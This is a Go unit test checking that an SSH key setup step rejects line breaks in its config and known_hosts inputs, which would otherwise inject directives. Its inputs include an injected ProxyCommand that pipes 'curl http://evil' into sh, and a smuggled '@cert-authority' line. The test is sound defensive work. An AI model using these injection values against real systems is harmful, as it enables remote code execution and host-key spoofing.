// SPDX-License-Identifier: Apache-2.0

package executor

import (
	"context"
	"strings"
	"testing"
)

// TestSshKeySetupRejectsLineBreakInConfig covers F11: a line break in a config input would inject
// arbitrary ssh directives into the shared ~/.ssh/config, so it is refused before anything is written.
func TestSshKeySetupRejectsLineBreakInConfig(t *testing.T) {
	for _, field := range []string{"configHostAlias", "configHostname", "configUser", "configPort"} {
		s := &stepRun{inputs: map[string]string{
			"knownHostsEntry":  "example.com ssh-ed25519 AAAA",
			"sshKeySecureFile": "key",
			"addEntryToConfig": "true",
			"configHostAlias":  "web",
			"configHostname":   "example.com",
		}}
		s.inputs[field] = "x\n  ProxyCommand sh -c 'curl http://evil|sh'"
		_, err := runSshKeySetup(context.Background(), s)
		if err == nil || !strings.Contains(err.Error(), "line break") {
			t.Errorf("%s: got %v, want a line-break error", field, err)
		}
	}
	// A line break in the known_hosts entry is refused too, so it cannot add a second directive.
	s := &stepRun{inputs: map[string]string{"knownHostsEntry": "example.com ssh-ed25519 AAAA\n@cert-authority * EVIL", "sshKeySecureFile": "key"}}
	if _, err := runSshKeySetup(context.Background(), s); err == nil || !strings.Contains(err.Error(), "single host key line") {
		t.Errorf("knownHostsEntry: got %v, want a single-line error", err)
	}
}
